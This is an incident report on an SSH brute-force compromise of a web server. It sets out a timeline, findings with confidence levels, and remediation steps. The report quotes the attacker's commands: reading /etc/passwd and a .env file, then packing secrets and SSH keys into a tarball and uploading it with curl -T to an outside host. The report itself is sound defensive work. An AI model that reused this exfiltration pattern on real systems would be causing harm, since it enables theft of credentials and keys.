All claims accepted. Here is the final report.

---

# Incident Report: web01 Compromise

## Executive Summary

On **April 13 at 02:11 UTC**, an external attacker at **198.51.100.147** brute-forced the SSH password of the `deploy` service account, gained interactive shell access, and **exfiltrated application secrets, configuration files, and SSH private keys** to an attacker-controlled HTTP server. The attacker then attempted to pivot to an internal host (10.20.0.31). No persistence mechanisms were left behind — this was a smash-and-grab operation.

---

## Attack Timeline

| Time (Apr 13) | Event | Evidence |
|---|---|---|
| 02:11:00 – 02:13:15 | 46 automated SSH password-guessing attempts against `deploy` (3-second intervals) | auth.log lines 225–270 |
| 02:13:22 | **Brute force succeeds** — password login accepted for `deploy` | auth.log line 271 |
| Post-login | Reconnaissance: `id`, `uname -a`, `cat /etc/passwd` | .bash_history lines 14–16 |
| Post-login | Reads application secrets: `cat /var/www/shop/.env` | .bash_history line 18 |
| Post-login | **Data exfiltration**: packages `.env`, app config, and SSH keys into `/tmp/.c.tgz`, uploads via `curl -T` to `http://198.51.100.147:8000/u`, then deletes the archive | .bash_history lines 19–21 |
| Post-login | **Lateral movement attempt**: SSH to `deploy@10.20.0.31` using stolen ed25519 key | .bash_history line 23 |
| Post-login | Session ends (`exit`) | .bash_history line 24 |

---

## Findings

### 1. SSH Brute Force — CONFIRMED
198.51.100.147 made 46 failed password attempts against the `deploy` account in ~2 minutes. The even 3-second spacing confirms automated tooling (e.g., Hydra, Medusa).

**Confidence: CONFIRMED** — verified against raw auth.log (lines 225–270).

### 2. Successful Compromise of `deploy` — CONFIRMED
The brute force succeeded at 02:13:22. The `deploy` account had a weak or guessable password and was exposed to external SSH with password authentication enabled.

**Confidence: CONFIRMED** — auth.log line 271 shows `Accepted password for deploy from 198.51.100.147`.

### 3. Data Exfiltration — CONFIRMED
The attacker stole three categories of sensitive data:
- **`/var/www/shop/.env`** — application environment file (likely contains database credentials, API keys, encryption keys for the Laravel shop application)
- **`/var/www/shop/config/`** — full application configuration directory
- **`/home/deploy/.ssh/`** — deploy user's SSH keys (id_ed25519 private key)

The data was bundled into a hidden tarball (`/tmp/.c.tgz`), uploaded to the attacker's server at `http://198.51.100.147:8000/u`, and the local copy was deleted to cover tracks.

**Confidence: CONFIRMED** — deploy's .bash_history lines 19–21 record the exact commands.

### 4. Lateral Movement Attempt — INFERENCE
The attacker used the stolen SSH key to reach `deploy@10.20.0.31` with host-key checking disabled. The `hostname; id` command pattern is classic internal reconnaissance. We cannot confirm from web01's evidence alone whether this succeeded.

**Confidence: INFERENCE** — the command is in bash_history (line 23), but success/failure can only be determined from 10.20.0.31's logs.

### 5. No Persistence Installed — CONFIRMED
The attacker did not install cron jobs, systemd units, SSH authorized_keys backdoors, webshells, new user accounts, or any other persistence mechanism. The filesystem is clean. This was a targeted data-theft operation, not a long-term foothold.

**Confidence: CONFIRMED** — full persistence scan, webshell scan, and user-event audit all returned clean.

### 6. Legitimate Baseline Established — CONFIRMED
Normal activity on web01 consists of three users (alice, bob, deploy) authenticating via public key from internal IPs (10.20.0.14/22/37). Alice performs routine sysadmin tasks; deploy's normal history is Laravel deployment commands. The attacker's activity is clearly anomalous against this baseline.

**Confidence: CONFIRMED** — consistent pattern across auth.log and both bash histories.

---

## Was Data Taken?

**Yes — confirmed.** Application secrets (.env), configuration files, and SSH private keys were exfiltrated to 198.51.100.147. The .env file for a Laravel shop application almost certainly contains database credentials and API keys, meaning the blast radius extends beyond web01 to any database or third-party service those credentials protect.

---

## Recommended Immediate Actions

1. **Rotate all credentials** in `/var/www/shop/.env` (database passwords, API keys, APP_KEY)
2. **Revoke and regenerate** deploy's SSH keypair (`id_ed25519`) on all hosts that trust it
3. **Investigate 10.20.0.31** for compromise (the attacker attempted lateral movement there)
4. **Disable SSH password authentication** — enforce public-key-only (`PasswordAuthentication no` in sshd_config)
5. **Implement fail2ban** or similar rate-limiting for SSH
6. **Change the `deploy` account password** immediately (or better: disable password login entirely for service accounts)
7. **Review access logs** on the shop database and any third-party APIs whose keys were in .env